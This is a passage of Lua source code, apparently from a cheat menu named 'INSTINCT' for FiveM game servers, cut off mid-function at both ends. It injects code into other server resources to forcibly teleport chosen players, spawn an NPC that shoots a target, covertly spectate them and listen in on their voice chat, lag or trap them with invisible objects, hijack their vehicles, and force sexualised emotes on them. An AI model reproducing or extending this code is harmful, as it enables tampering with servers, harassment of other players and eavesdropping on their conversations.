                                                    SafeRunNative(SetEntityVisible, PlayerPedId(), true, true)
                                                    SafeRunNative(SetEntityCoordsNoOffset, PlayerPedId(), d.x, d.y, d.z, true, true, false)
                                                    SafeRunNative(Wait, 1)
                                                end)
                                            ]], playerId))
                                        end
                                    end
                                    self:Notify("success", "INSTINCT", "Launch V3 Engaged", 3000)
                                end
                            end
                        },
                        { icon = "", type = "scrollable", value = 1, values = { "Chiliad", "Vinewood", "Maze Bank", "Waypoint", "Bring Target", "Custom Coords"}, label = "Bring Player", desc = 'This will attempt to bring player into specific location.',
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                if value == "Chiliad" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        executeCode(targetSafeRes, string.format([[
                                            local myPed = PlayerPedId()
                                            local sid = %d
                                            local player = GetPlayerFromServerId(sid)
                                            local targetPed = GetPlayerPed(player)

                                            if DoesEntityExist(targetPed) then
                                                local originalCoords = GetEntityCoords(myPed)
                                                local destX, destY, destZ, destH = 450.0, 5580.0, 800.0, 0.0
                                                local targetCoords = GetEntityCoords(targetPed)

                                                SafeRunNative(ClearPedTasksImmediately, myPed)
                                                SafeRunNative(SetEntityVisible, myPed, false, false)
                                                SafeRunNative(SetEntityCollision, myPed, false, false)
                                                SafeRunNative(SetEntityCoordsNoOffset, myPed, targetCoords.x, targetCoords.y, targetCoords.z, false, false, false)
                                                SafeRunNative(Wait, 200)
                                                SafeRunNative(ExecuteCommand, "carry")
                                                SafeRunNative(Wait, 200)
                                                SafeRunNative(SetEntityCoordsNoOffset, myPed, destX, destY, destZ, false, false, false)
                                                SafeRunNative(SetEntityHeading, myPed, destH)
                                                SafeRunNative(Wait, 200)
                                                SafeRunNative(ExecuteCommand, "carry")
                                                SafeRunNative(Wait, 200)
                                                SafeRunNative(SetEntityCoordsNoOffset, myPed, originalCoords.x, originalCoords.y, originalCoords.z, false, false, false)
                                                SafeRunNative(SetEntityCollision, myPed, true, true)
                                                SafeRunNative(SetEntityVisible, myPed, true, false)
                                            end
                                        ]], playerId))
                                    end
                                    self:Notify("success", "INSTINCT", "Successfully bring the player into Chiliad.", 3000)
                                elseif value == "Vinewood" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetSafeRes, string.format([[
                                            local myPed = PlayerPedId()
                                            local sid = %d
                                            local player = GetPlayerFromServerId(sid)
                                            local targetPed = GetPlayerPed(player)

                                            if DoesEntityExist(targetPed) then
                                                local originalCoords = GetEntityCoords(myPed)
                                                local destX, destY, destZ, destH = 742.40, 1271.51, 383.17, 180.50
                                                local targetCoords = GetEntityCoords(targetPed)

                                                ClearPedTasksImmediately(myPed)
                                                SetEntityVisible(myPed, false, false)
                                                SetEntityCollision(myPed, false, false)
                                                SetEntityCoordsNoOffset(myPed, targetCoords.x, targetCoords.y, targetCoords.z, false, false, false)
                                                Wait(200)
                                                ExecuteCommand("carry")
                                                Wait(200)
                                                SetEntityCoordsNoOffset(myPed, destX, destY, destZ, false, false, false)
                                                SetEntityHeading(myPed, destH)
                                                Wait(200)
                                                ExecuteCommand("carry")
                                                Wait(200)
                                                SetEntityCoordsNoOffset(myPed, originalCoords.x, originalCoords.y, originalCoords.z, false, false, false)
                                                SetEntityCollision(myPed, true, true)
                                                SetEntityVisible(myPed, true, false)
                                            end
                                        ]], playerId))
                                    end
                                    self:Notify("success", "INSTINCT", "Successfully bring the player into Vinewood.", 3000)
                                elseif value == "Maze Bank" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetSafeRes, string.format([[
                                            local myPed = PlayerPedId()
                                            local sid = %d
                                            local player = GetPlayerFromServerId(sid)
                                            local targetPed = GetPlayerPed(player)

                                            if DoesEntityExist(targetPed) then
                                                local originalCoords = GetEntityCoords(myPed)
                                                local destX, destY, destZ, destH = -75.28, -818.84, 326.17, 86.72
                                                local targetCoords = GetEntityCoords(targetPed)

                                                ClearPedTasksImmediately(myPed)
                                                SetEntityVisible(myPed, false, false)
                                                SetEntityCollision(myPed, false, false)
                                                SetEntityCoordsNoOffset(myPed, targetCoords.x, targetCoords.y, targetCoords.z, false, false, false)
                                                Wait(200)
                                                ExecuteCommand("carry")
                                                Wait(200)
                                                SetEntityCoordsNoOffset(myPed, destX, destY, destZ, false, false, false)
                                                SetEntityHeading(myPed, destH)
                                                Wait(200)
                                                ExecuteCommand("carry")
                                                Wait(200)
                                                SetEntityCoordsNoOffset(myPed, originalCoords.x, originalCoords.y, originalCoords.z, false, false, false)
                                                SetEntityCollision(myPed, true, true)
                                                SetEntityVisible(myPed, true, false)
                                            end
                                        ]], playerId))
                                    end
                                    self:Notify("success", "INSTINCT", "Successfully bring the player into Maze Bank.", 3000)
                                elseif value == "Waypoint" then
                                    if not IsWaypointActive() then
                                        self:Notify("error", "INSTINCT", "You must set a waypoint on the map first!", 3000)
                                        return
                                    end

                                    local waypointBlip = GetFirstBlipInfoId(8)
                                    local waypointCoords = GetBlipInfoIdCoord(waypointBlip)

                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetSafeRes, string.format([[
                                            local myPed = PlayerPedId()
                                            local sid = %d
                                            local player = GetPlayerFromServerId(sid)
                                            local targetPed = GetPlayerPed(player)

                                            if DoesEntityExist(targetPed) then
                                                local originalCoords = GetEntityCoords(myPed)
                                                local destX, destY = %f, %f
                                                local targetCoords = GetEntityCoords(targetPed)
                                                local foundGround, groundZ = GetGroundZFor_3dCoord(destX, destY, 800.0, 0)
                                                if not foundGround then groundZ = 0.0 end

                                                ClearPedTasksImmediately(myPed)
                                                SetEntityVisible(myPed, false, false)
                                                SetEntityCollision(myPed, false, false)
                                                
                                                SetEntityCoordsNoOffset(myPed, targetCoords.x, targetCoords.y, targetCoords.z, false, false, false)
                                                Wait(250)
                                                ExecuteCommand("carry")
                                                Wait(250)
                                                
                                                SetEntityCoordsNoOffset(myPed, destX, destY, groundZ + 2.0, false, false, false)
                                                Wait(250)
                                                ExecuteCommand("carry")
                                                Wait(250)
                                                
                                                SetEntityCoordsNoOffset(myPed, originalCoords.x, originalCoords.y, originalCoords.z, false, false, false)
                                                SetEntityCollision(myPed, true, true)
                                                SetEntityVisible(myPed, true, false)
                                            end
                                        ]], playerId, waypointCoords.x, waypointCoords.y))
                                    end
                                    self:Notify("success", "INSTINCT", "Sent players to your Waypoint!", 3000)
                                elseif value == "Bring Target" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetSafeRes, string.format([[
                                            local sid = %d
                                            local myPed = PlayerPedId()
                                            local targetPlayer = GetPlayerFromServerId(sid)
                                            local playerPed = GetPlayerPed(targetPlayer)
                                            
                                            if DoesEntityExist(playerPed) then
                                                local oldCoords = GetEntityCoords(myPed)
                                                local oldHeading = GetEntityHeading(myPed)
                                                local playerCoords = GetEntityCoords(playerPed)
                                                local playerHeading = GetEntityHeading(playerPed)

                                                SetEntityCoords(myPed, playerCoords.x, playerCoords.y, playerCoords.z, false, false, false, false)
                                                SetEntityHeading(myPed, playerHeading)
                                                Wait(200)
                                                SetEntityVisible(myPed, false, false)
                                                SetEntityAlpha(myPed, 0, false)
                                                ExecuteCommand("carry")
                                                Wait(500)
                                                SetEntityCoords(myPed, oldCoords.x, oldCoords.y, oldCoords.z, false, false, false, false)
                                                SetEntityHeading(myPed, oldHeading)
                                                SetEntityVisible(myPed, true, false)
                                                SetEntityCollision(myPed, true, true)
                                                ResetEntityAlpha(myPed)
                                                Wait(200)
                                                ExecuteCommand("carry")
                                            end
                                        ]], playerId))
                                    end
                                    self:Notify("success", "INSTINCT", "Successfully bring the target to you.", 3000)
                                elseif value == "Custom Coords" then
                                    KeyboardInput("Coords (x, y, z, h)", "", function(val)
                                        if val and val ~= "" then
                                            local x, y, z, h = string.match(val, "([^,]+),([^,]+),([^,]+),([^,]+)")

                                            if not x then
                                                x, y, z = string.match(val, "([^,]+),([^,]+),([^,]+)")
                                                h = 0.0
                                            end

                                            if x and y and z then
                                                for _, playerId in ipairs(targetPlayers) do
                                                    MachoInjectResource(targetSafeRes, string.format([[
                                                        local myPed = PlayerPedId()
                                                        local sid = %d
                                                        local player = GetPlayerFromServerId(sid)
                                                        local targetPed = GetPlayerPed(player)

                                                        if DoesEntityExist(targetPed) then
                                                            local originalCoords = GetEntityCoords(myPed)
                                                            local destX, destY, destZ, destH = %.2f, %.2f, %.2f, %.2f
                                                            local targetCoords = GetEntityCoords(targetPed)

                                                            ClearPedTasksImmediately(myPed)
                                                            SetEntityVisible(myPed, false, false)
                                                            SetEntityCollision(myPed, false, false)
                                                            
                                                            SetEntityCoordsNoOffset(myPed, targetCoords.x, targetCoords.y, targetCoords.z, false, false, false)
                                                            Wait(300)
                                                            ExecuteCommand("carry")
                                                            Wait(300)
                                                            
                                                            SetEntityCoordsNoOffset(myPed, destX, destY, destZ, false, false, false)
                                                            SetEntityHeading(myPed, destH)
                                                            Wait(300)
                                                            ExecuteCommand("carry")
                                                            Wait(300)
                                                            
                                                            SetEntityCoordsNoOffset(myPed, originalCoords.x, originalCoords.y, originalCoords.z, false, false, false)
                                                            SetEntityCollision(myPed, true, true)
                                                            SetEntityVisible(myPed, true, false)
                                                        end
                                                    ]], playerId, tonumber(x), tonumber(y), tonumber(z), tonumber(h)))
                                                end
                                                self:Notify("success", "INSTINCT", "Transporting target to custom coordinates.", 3000)
                                            else
                                                self:Notify("error", "INSTINCT", "Invalid Format! Use: x, y, z, h", 3000)
                                            end
                                        end
                                    end, "typeable")
                                end
                            end
                        },
                        { type = "scrollable", label = "Kill Player NPC", scrollType = "onEnter", value = 1, values = {"Pistol", "Pistol.50", "Sniper Rifle"},
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, isSelected in pairs(CPlayers) do
                                    if isSelected then targetPlayers[#targetPlayers + 1] = serverId end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local weaponMap = {
                                    ["Pistol"] = "weapon_pistol",
                                    ["Pistol.50"] = "weapon_pistol50",
                                    ["Sniper Rifle"] = "weapon_sniperrifle"
                                }
                                local weaponHash = weaponMap[value]
                                local targetID = tonumber(targetPlayers[1])
                                MachoInjectResource(targetSafeRes, ([[
                                    local targetPed = GetPlayerPed(GetPlayerFromServerId(%d))
                                    local npcModel = "mp_m_freemode_01"
                                    local theWeapon = "%s"
                                    local coords = GetEntityCoords(targetPed)

                                    RequestModel(npcModel)
                                    while not HasModelLoaded(npcModel) do
                                        Wait(0)
                                    end

                                    local npcPed = CreatePed(4, GetHashKey(npcModel), coords.x + 10, coords.y, coords.z, 0.0, true, true)

                                    if DoesEntityExist(npcPed) then
                                        SetPedCanRagdoll(npcPed, false)
                                        FreezeEntityPosition(npcPed, true)
                                        GiveWeaponToPed(npcPed, GetHashKey(theWeapon), 250, false, true)
                                        SetWeaponDamageModifier(GetHashKey(theWeapon), 1000.0)
                                        SetPedCombatAttributes(npcPed, 5, true)
                                        SetPedCombatRange(npcPed, 2)
                                        SetPedCombatMovement(npcPed, 3)
                                        TaskCombatPed(npcPed, playerPed, 0, 16)
                                        local headBone = GetPedBoneIndex(targetPed, 31086)
                                        local targetCoords = GetPedBoneCoords(targetPed, headBone, 0.0, 0.0, 0.0)
                                        TaskShootAtCoord(npcPed, targetCoords.x, targetCoords.y, targetCoords.z, 1000, GetHashKey("FIRING_PATTERN_SINGLE_SHOT"))
                                        Wait(1000)
                                        DeleteEntity(npcPed)
                                    end

                                    SetModelAsNoLongerNeeded(GetHashKey(npcModel))
                                ]]):format(targetID, weaponHash))
                                self:Notify("success", "INSTINCT", "Successfully Kill Player NPC", 3000)
                            end
                        },
                        { type = "divider", label = "Toggles" },
                        { type = "checkbox", label = "Spectate Player", checked = false, desc = 'This will attempt to Spectate the player',
                            onSelect = function(checked)
                                local targetPlayers = {}
                                for serverId, isSelected in pairs(CPlayers) do
                                    if isSelected then targetPlayers[#targetPlayers + 1] = serverId end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end
                                local targetID = tonumber(targetPlayers[1])
                                if checked then
                                    executeCode('any', string.format([[
                                        _G.__SpectateRunning = true
                                        local tgtPed = GetPlayerPed(GetPlayerFromServerId(%d))
                                        local cam = SafeRunNative(CreateCam, "DEFAULT_SCRIPTED_CAMERA", true)
                                        _G.__SpectateCam = cam
                                        SafeRunNative(SetCamActive, cam, true)
                                        SafeRunNative(RenderScriptCams, true, false, 0, true, false)
                                        local function enableSpectateVoice()
                                            local players = GetActivePlayers()
                                            for i = 1, #players do
                                                local ply = players[i]
                                                local sid = GetPlayerServerId(ply)
                                                if sid ~= GetPlayerServerId(PlayerId()) then
                                                    local ch = MumbleGetVoiceChannelFromServerId(sid)
                                                    if ch ~= -1 then
                                                        MumbleAddVoiceChannelListen(ch)
                                                    end
                                                end
                                            end
                                        end

                                        enableSpectateVoice()

                                        SafeRunNative(CreateThread, function()
                                            local distanceBehind = 3.0
                                            local baseHeight = 1.0

                                            while _G.__SpectateRunning and tgtPed and DoesEntityExist(tgtPed) do
                                                Wait(1)
                                                local coords = GetEntityCoords(tgtPed)
                                                SafeRunNative(RequestAdditionalCollisionAtCoord, coords.x, coords.y, coords.z)
                                                SafeRunNative(SetFocusPosAndVel, coords.x, coords.y, coords.z, 0.0, 0.0, 0.0)
                                                local camRot = GetGameplayCamRot(0)
                                                local pitch = -math.rad(camRot.x)
                                                local heading = math.rad(camRot.z)

                                                local offsetX = -math.sin(heading) * math.cos(pitch) * distanceBehind
                                                local offsetY =  math.cos(heading) * math.cos(pitch) * distanceBehind
                                                local offsetZ =  math.sin(pitch) * distanceBehind

                                                local camX = coords.x + offsetX
                                                local camY = coords.y + offsetY
                                                local camZ = coords.z + baseHeight + offsetZ

                                                SafeRunNative(SetCamCoord, cam, camX, camY, camZ)
                                                SafeRunNative(PointCamAtEntity, cam, tgtPed, 0.0, 0.0, 0.8, true)

                                                tgtPed = GetPlayerPed(GetPlayerFromServerId(%d))
                                            end

                                            ClearFocus()
                                            SafeRunNative(RenderScriptCams, false, false, 0, true, false)
                                            SafeRunNative(DestroyCam, cam, false)
                                            _G.__SpectateCam = nil
                                        end)
                                    ]], targetID, targetID))
                                else
                                    executeCode('any', [[
                                        _G.__SpectateRunning = false
                                        if _G.__SpectateCam then
                                            ClearFocus()
                                            SafeRunNative(RenderScriptCams, false, false, 0, true, false)
                                            SafeRunNative(DestroyCam, _G.__SpectateCam, false)
                                            _G.__SpectateCam = nil
                                        end

                                        local players = GetActivePlayers()
                                        for i = 1, #players do
                                            local ply = players[i]
                                            local sid = GetPlayerServerId(ply)
                                            if sid ~= GetPlayerServerId(PlayerId()) then
                                                local ch = MumbleGetVoiceChannelFromServerId(sid)
                                                if ch ~= -1 then
                                                    MumbleRemoveVoiceChannelListen(ch)
                                                end
                                            end
                                        end
                                    ]])
                                end
                            end
                        },
                        { type = "checkbox", label = "Bug Player", desc = "This will attemp to lag the player", checked = false,
                            onSelect = function(checked)
                                local targetPlayers = {}
                                for serverId, checkeds in pairs(CPlayers) do
                                    if checkeds then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetServerId = targetPlayers[1]
                                if checked then
                                    MachoInjectResource(targetSafeRes, string.format([[
                                        _G.cageObjs = {}
                                        _G.cageFollow = true

                                        local targetPlayer = GetPlayerFromServerId(%d)
                                        if not targetPlayer or targetPlayer == -1 then return end

                                        local targetPed = GetPlayerPed(targetPlayer)
                                        if not DoesEntityExist(targetPed) then return end

                                        local model = joaat("adder")

                                        RequestModel(model)
                                        while not HasModelLoaded(model) do Wait(0) end

                                        local offsets = {
                                            vector3( 1.6,  0.0, 0.0),
                                            vector3(-1.6,  0.0, 0.0),
                                            vector3( 0.0,  1.6, 0.0),
                                            vector3( 0.0, -1.6, 0.0),
                                            vector3( 1.1,  1.1, 0.0),
                                            vector3(-1.1,  1.1, 0.0),
                                            vector3( 1.1, -1.1, 0.0),
                                            vector3(-1.1, -1.1, 0.0),
                                        }

                                        for _, off in ipairs(offsets) do
                                            local obj = CreateObject(
                                                model,
                                                0.0, 0.0, 0.0,
                                                true, true, false
                                            )

                                            NetworkRequestControlOfEntity(obj)
                                            local t = GetGameTimer() + 2000
                                            while not NetworkHasControlOfEntity(obj) and GetGameTimer() < t do
                                                Wait(0)
                                            end

                                            local netId = NetworkGetNetworkIdFromEntity(obj)
                                            SetNetworkIdExistsOnAllMachines(netId, true)
                                            SetNetworkIdCanMigrate(netId, false)

                                            SetEntityCollision(obj, true, true)
                                            SetEntityAlpha(obj, 0, false)
                                            SetEntityVisible(obj, false, false)
                                            SetEntityInvincible(obj, true)
                                            FreezeEntityPosition(obj, true)

                                            table.insert(_G.cageObjs, { entity = obj, offset = off })
                                        end

                                        CreateThread(function()
                                            while _G.cageFollow do
                                                if not DoesEntityExist(targetPed) then break end

                                                local baseCoords = GetEntityCoords(targetPed)
                                                local heading = GetEntityHeading(targetPed)

                                                for _, data in ipairs(_G.cageObjs) do
                                                    if DoesEntityExist(data.entity) then
                                                        local world = GetOffsetFromEntityInWorldCoords(
                                                            targetPed,
                                                            data.offset.x,
                                                            data.offset.y,
                                                            -1.0
                                                        )
                                                        SetEntityCoordsNoOffset(
                                                            data.entity,
                                                            world.x,
                                                            world.y,
                                                            world.z,
                                                            false, false, false
                                                        )
                                                        SetEntityHeading(data.entity, heading)
                                                    end
                                                end

                                                Wait(0)
                                            end
                                        end)

                                        SetModelAsNoLongerNeeded(model)
                                    ]], targetServerId))
                                else
                                    MachoInjectResource(targetSafeRes, [[
                                        _G.cageFollow = false
                                        if not _G.cageObjs then return end

                                        for _, data in ipairs(_G.cageObjs) do
                                            if DoesEntityExist(data.entity) then
                                                NetworkRequestControlOfEntity(data.entity)
                                                local t = GetGameTimer() + 2000
                                                while not NetworkHasControlOfEntity(data.entity) and GetGameTimer() < t do
                                                    Wait(0)
                                                end
                                                DeleteEntity(data.entity)
                                            end
                                        end

                                        _G.cageObjs = nil
                                    ]])
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Bug Player V2",
                            desc = "Bug target extreme camera lag and movement lock.",
                            checked = false,
                            onSelect = function(checked)
                                local targetPlayers = {}
                                for serverId, checkeds in pairs(CPlayers) do
                                    if checkeds then targetPlayers[#targetPlayers + 1] = serverId end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetId = targetPlayers[1]
                                if checked then
                                    MachoInjectResource(targetSafeRes, string.format([[
                                        _G.TitanBugActive = true
                                        _G.TitanObjs = {}

                                        local targetServerId = %d
                                        local propModel = joaat("adder")

                                        RequestModel(propModel)
                                        while not HasModelLoaded(propModel) do Wait(0) end

                                        local pId = GetPlayerFromServerId(targetServerId)
                                        local targetPed = GetPlayerPed(pId)

                                        local positions = {
                                            vector3(1.2, 0, 0), vector3(-1.2, 0, 0),
                                            vector3(0, 1.2, 0), vector3(0, -1.2, 0)
                                        }

                                        for _, pos in ipairs(positions) do
                                            local obj = CreateObject(propModel, GetEntityCoords(targetPed), true, true, false)
                                            SetEntityVisible(obj, false, false)
                                            SetEntityAlpha(obj, 0, false)
                                            SetEntityCollision(obj, true, true)
                                            SetActivateObjectPhysicsAsSoonAsItIsUnfrozen(obj, true)
                                            table.insert(_G.TitanObjs, {ent = obj, off = pos})
                                        end

                                        CreateThread(function()
                                            local rotation = 0
                                            while _G.TitanBugActive do
                                                local pIdLoop = GetPlayerFromServerId(targetServerId)
                                                local ped = GetPlayerPed(pIdLoop)
                                                
                                                if not DoesEntityExist(ped) then break end
                                                
                                                rotation = rotation + 45 
                                                local jitter = (math.random(-20, 20) / 100)

                                                for _, data in ipairs(_G.TitanObjs) do
                                                    if DoesEntityExist(data.ent) then
                                                        local worldPos = GetOffsetFromEntityInWorldCoords(ped, data.off.x + jitter, data.off.y + jitter, -0.5)
                                                        
                                                        SetEntityCoordsNoOffset(data.ent, worldPos.x, worldPos.y, worldPos.z, false, false, false)
                                                        SetEntityRotation(data.ent, rotation, rotation, rotation, 2, true)
                                                        
                                                        ApplyForceToEntity(data.ent, 1, 0, 0, 0.1, 0, 0, 0, 0, true, true, true, false, true)
                                                    end
                                                end
                                                Wait(0)
                                            end
                                        end)
                                    ]], targetId))
                                    self:Notify("success", "Bug Player V2", "Extreme Bug Injected!", 3000)
                                else
                                    MachoInjectResource(targetSafeRes, [[
                                        _G.TitanBugActive = false
                                        if _G.TitanObjs then
                                            for _, data in ipairs(_G.TitanObjs) do
                                                if DoesEntityExist(data.ent) then DeleteEntity(data.ent) end
                                            end
                                        end
                                        _G.TitanObjs = nil
                                    ]])
                                    self:Notify("info", "Bug Player V2", "Bug Cleaned", 3000)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Fly Vehicle",
                            checked = false,
                            onSelect = function(checked)
                                local targetPlayers = {}
                                for serverId, checkeds in pairs(CPlayers) do
                                    if checkeds then targetPlayers[#targetPlayers + 1] = serverId end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetId = targetPlayers[1]
                                if checked then
                                    MachoInjectResource(targetSafeRes, string.format([[
                                        _G.FlyVehicle = true
                                        local targetServerId = %d
                                        local player = PlayerPedId()

                                        if not _G.OriginalCoords then
                                            _G.OriginalCoords = GetEntityCoords(player)
                                        end

                                        local function RequestControl(entity, timeoutMs)
                                            timeoutMs = timeoutMs or 600
                                            local start = GetGameTimer()
                                            while (GetGameTimer() - start) < timeoutMs do
                                                if NetworkHasControlOfEntity(entity) then return true end
                                                NetworkRequestControlOfEntity(entity)
                                                Wait(0)
                                            end
                                            return NetworkHasControlOfEntity(entity)
                                        end

                                        local function HijackDriverSeat(vehicle)
                                            if not DoesEntityExist(vehicle) then return nil end
                                            local driver = GetPedInVehicleSeat(vehicle, -1)
                                            
                                            SetEntityVisible(player, false, false)
                                            SetEntityAlpha(player, 0, false)
                                            RequestControl(vehicle, 250)

                                            if driver ~= 0 and driver ~= player then
                                                RequestControl(driver, 250)
                                                DeletePed(driver)
                                                Wait(50)
                                            end

                                            TaskWarpPedIntoVehicle(player, vehicle, -1)
                                            Wait(50)
                                            return vehicle
                                        end

                                        local function GetCameraDirection()
                                            local rot = GetGameplayCamRot(2)
                                            local pitch, yaw = math.rad(rot.x), math.rad(rot.z)
                                            local cosPitch = math.cos(pitch)
                                            return vector3(-math.sin(yaw) * cosPitch, math.cos(yaw) * cosPitch, math.sin(pitch))
                                        end

                                        local function FlyWhereYouLook(vehicle, speed)
                                            if not DoesEntityExist(vehicle) then return end
                                            RequestControl(vehicle, 50)
                                            local direction = GetCameraDirection()
                                            SetEntityVelocity(vehicle, direction.x * speed, direction.y * speed, direction.z * speed)
                                            local rot = GetEntityRotation(vehicle, 2)
                                            SetEntityRotation(vehicle, 0.0, 0.0, rot.z, 2, true)
                                        end

                                        CreateThread(function()
                                            while _G.FlyVehicle do
                                                local targetPlayer = GetPlayerFromServerId(targetServerId)
                                                if targetPlayer ~= -1 then
                                                    local targetPed = GetPlayerPed(targetPlayer)
                                                    if DoesEntityExist(targetPed) and IsPedInAnyVehicle(targetPed, false) then
                                                        local targetVehicle = GetVehiclePedIsUsing(targetPed)
                                                        if DoesEntityExist(targetVehicle) then
                                                            local hijackedVehicle = HijackDriverSeat(targetVehicle)
                                                            if hijackedVehicle then
                                                                local flySpeed = 50.0
                                                                while _G.FlyVehicle and IsPedInVehicle(player, hijackedVehicle, false) do
                                                                    FlyWhereYouLook(hijackedVehicle, flySpeed)
                                                                    Wait(0)
                                                                end
                                                            end
                                                        end
                                                    end
                                                end
                                                Wait(200)
                                            end
                                        end)
                                    ]], targetId))
                                    self:Notify("success", "INSTINCT", "Target Hijacked!", 3000)
                                else
                                    MachoInjectResource(targetSafeRes, [[
                                        _G.FlyVehicle = false
                                        local player = PlayerPedId()

                                        if _G.OriginalCoords then
                                            SetEntityCoords(player, _G.OriginalCoords.x, _G.OriginalCoords.y, _G.OriginalCoords.z, false, false, false, false)
                                            _G.OriginalCoords = nil -- Reset for next time
                                        end

                                        SetEntityVisible(player, true, false)
                                        ResetEntityAlpha(player)
                                        SetEntityCollision(player, true, true)
                                    ]])
                                    self:Notify("info", "INSTINCT", "Returned to Last Position", 3000)
                                end
                            end
                        },
                        { type = "divider", label = "Emotes" },
                        {
                            type = "scrollable-checkbox",
                            label = "Emote Troll",
                            checked = false,
                            value = 1,
                            values = {"Twerk On Them", "Give Them Backshots", "Blame Arrest", "Blame Carry", "Piggy Back", "Pasan", "Blow Driver"},
                            onSelect = function(selectedValue, checked)
                                if checked then
                                    local targets = {}
                                    for serverId, isSelected in pairs(CPlayers) do
                                        if isSelected then
                                            table.insert(targets, serverId)
                                        end
                                    end

                                    if #targets == 0 then
                                        self:Notify("error", "INSTINCT", "Select a player first!", 3000)
                                        return
                                    end

                                    local actionName = type(selectedValue) == "string" and selectedValue or "Unknown"

                                    for _, targetId in ipairs(targets) do
                                        if actionName == "Twerk On Them" then
                                            executeCode("any", string.format([[
                                                SafeRunNative(CreateThread, function()
                                                    local targetId = %d
                                                    local playerPed = PlayerPedId()
                                                    local pIndex = GetPlayerFromServerId(targetId)
                                                    if pIndex == -1 then return end
                                                    local targetPed = GetPlayerPed(pIndex)
                                                    
                                                    if not DoesEntityExist(targetPed) or targetPed == playerPed then return end

                                                    local dict = "switch@trevor@mocks_lapdance"
                                                    RequestAnimDict(dict)
                                                    while not HasAnimDictLoaded(dict) do SafeRunNative(Wait, 0) end

                                                    SafeRunNative(AttachEntityToEntity, playerPed, targetPed, 11816, 0.05, 0.38, 0.0, 0.0, 0.0, 0.0, false, false, false, false, 2, true)
                                                    SafeRunNative(TaskPlayAnim, playerPed, dict, "001443_01_trvs_28_idle_stripper", 8.0, -8.0, -1, 33, 0, false, false, false)
                                                    
                                                    TrollingActive = true
                                                    while TrollingActive do
                                                        SafeRunNative(Wait, 1000)
                                                        if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then
                                                            TrollingActive = false
                                                            break
                                                        end
                                                    end
                                                    SafeRunNative(DetachEntity, playerPed, true, false)
                                                    SafeRunNative(ClearPedTasks, playerPed)
                                                end)
                                            ]], tonumber(targetId)))
                                        elseif actionName == "Give Them Backshots" then
                                            executeCode("any", string.format([[
                                                SafeRunNative(CreateThread, function()
                                                    local targetId = %d
                                                    local playerPed = PlayerPedId()
                                                    local pIndex = GetPlayerFromServerId(targetId)
                                                    if pIndex == -1 then return end
                                                    local targetPed = GetPlayerPed(pIndex)
                                                    
                                                    if not DoesEntityExist(targetPed) or targetPed == playerPed then return end

                                                    local dict = "rcmpaparazzo_2"
                                                    RequestAnimDict(dict)
                                                    while not HasAnimDictLoaded(dict) do SafeRunNative(Wait, 0) end

                                                    SafeRunNative(AttachEntityToEntity, playerPed, targetPed, 4103, 0.04, -0.4, 0.1, 0.0, 0.0, 0.0, false, false, false, false, 2, true)
                                                    SafeRunNative(TaskPlayAnim, playerPed, dict, "shag_loop_a", 8.0, -8.0, 100000, 33, 0, false, false, false)
                                                    SafeRunNative(TaskPlayAnim, targetPed, dict, "shag_loop_poppy", 2.0, 2.5, -1, 49, 0, 0, 0, 0)
                                                    
                                                    TrollingActive = true
                                                    while TrollingActive do
                                                        SafeRunNative(Wait, 1000)
                                                        if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then
                                                            TrollingActive = false
                                                            break
                                                        end
                                                    end
                                                    SafeRunNative(DetachEntity, playerPed, true, false)
                                                    SafeRunNative(ClearPedTasks, playerPed)
                                                end)
                                            ]], tonumber(targetId)))
                                        elseif actionName == "Blame Arrest" then
                                            executeCode("any", string.format([[
                                                SafeRunNative(CreateThread, function()
                                                    local targetId = %d
                                                    local playerPed = PlayerPedId()
                                                    local pIndex = GetPlayerFromServerId(targetId)
                                                    if pIndex == -1 then return end
                                                    local targetPed = GetPlayerPed(pIndex)
                                                    
                                                    if not DoesEntityExist(targetPed) or targetPed == playerPed then return end

                                                    local dict = "mp_arresting"
                                                    RequestAnimDict(dict)
                                                    while not HasAnimDictLoaded(dict) do SafeRunNative(Wait, 0) end

                                                    SafeRunNative(AttachEntityToEntity, PlayerPedId(), targetPed, 4103, 0.35, 0.38, 0.0, 0.0, 0.0, 0.0, false, false, false, false, 2, true)
                                                    SafeRunNative(TaskPlayAnim, PlayerPedId(), "mp_arresting", "idle", 8.0, -8, -1, 49, 0.0, false, false, false)
                                                    
                                                    TrollingActive = true
                                                    while TrollingActive do
                                                        SafeRunNative(Wait, 1000)
                                                        if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then
                                                            TrollingActive = false
                                                            break
                                                        end
                                                    end
                                                    SafeRunNative(DetachEntity, playerPed, true, false)
                                                    SafeRunNative(ClearPedTasks, playerPed)
                                                end)
                                            ]], tonumber(targetId)))
                                        elseif actionName == "Blame Carry" then
                                            executeCode("any", string.format([[
                                                SafeRunNative(CreateThread, function()
                                                    local targetId = %d
                                                    local playerPed = PlayerPedId()
                                                    local pIndex = GetPlayerFromServerId(targetId)
                                                    if pIndex == -1 then return end
                                                    local targetPed = GetPlayerPed(pIndex)
                                                    
                                                    if not DoesEntityExist(targetPed) or targetPed == playerPed then return end

                                                    local dict = "nm"
                                                    RequestAnimDict(dict)
